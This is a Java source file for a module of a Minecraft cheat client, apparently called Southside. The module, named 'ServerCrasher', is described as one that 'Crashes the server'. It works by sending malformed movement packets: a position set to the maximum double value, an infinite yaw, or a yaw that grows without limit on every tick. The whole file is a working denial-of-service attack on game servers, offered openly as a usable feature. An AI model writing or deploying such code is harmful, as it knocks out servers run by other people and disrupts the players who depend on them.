package dev.southside.module.impl.misc;

import dev.southside.Southside;
import dev.southside.event.Stage;
import dev.southside.orbit.EventHandler;
import dev.southside.event.events.MotionEvent;
import dev.southside.module.Category;
import dev.southside.module.Module;
import dev.southside.module.ModuleManager;
import cc.polyfrost.oneconfig.config.options.impl.Dropdown;
import cc.polyfrost.oneconfig.config.options.impl.Slider;
import net.minecraft.client.MinecraftClient;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket.LookAndOnGround;
import net.minecraft.network.packet.c2s.play.PlayerMoveC2SPacket.PositionAndOnGround;
import net.minecraft.util.math.Vec3d;

public class ServerCrasher extends Module {
   public Dropdown mode = new Dropdown("Mode", "HighYaw", "HighYaw", "FarPosition", "InfYaw");
   public Slider yawIncrement = new Slider("Yaw Increment", 1000, 100, 1000000, 100);
   public float highYaw = 0.0F;

   @Override
   public void onEnable() {
      if (MinecraftClient.getInstance() == null
         || MinecraftClient.getInstance().player == null
         || MinecraftClient.getInstance().world == null) {
         return;
      }

      this.highYaw = MinecraftClient.getInstance().player.getYaw();

      switch (this.mode.getCurrentValue()) {
         case "FarPosition" -> {
            Vec3d vec3d = new Vec3d(Double.MAX_VALUE, Double.MAX_VALUE, Double.MAX_VALUE);
            Module.minecraftClient
                    .player
                    .networkHandler
                    .sendPacket(
                            new PositionAndOnGround(vec3d.x, vec3d.y, vec3d.z, Module.minecraftClient.player.isOnGround(), Module.minecraftClient.player.horizontalCollision)
                    );
         }
         case "InfYaw" -> {
            Module.minecraftClient
                    .player
                    .networkHandler
                    .sendPacket(
                            new LookAndOnGround(
                                    Float.MAX_VALUE,
                                    Module.minecraftClient.player.getPitch(),
                                    Module.minecraftClient.player.isOnGround(),
                                    Module.minecraftClient.player.horizontalCollision
                            )
                    );
         }
         case "HighYaw" -> {
         }
         default -> this.setEnabled(false);
      }
   }

   public ServerCrasher() {
      super(Category.Misc, "ServerCrasher", "Crashes the server");
   }

   @EventHandler
   public void onMotion(MotionEvent motionEvent) {
      if (motionEvent.getPhase() != Stage.PRE || !this.mode.isMode("HighYaw")) {
         return;
      }

      this.highYaw += this.yawIncrement.getValue().floatValue();

      motionEvent.setYaw(this.highYaw);
      motionEvent.setRotationModified(true);
   }
}
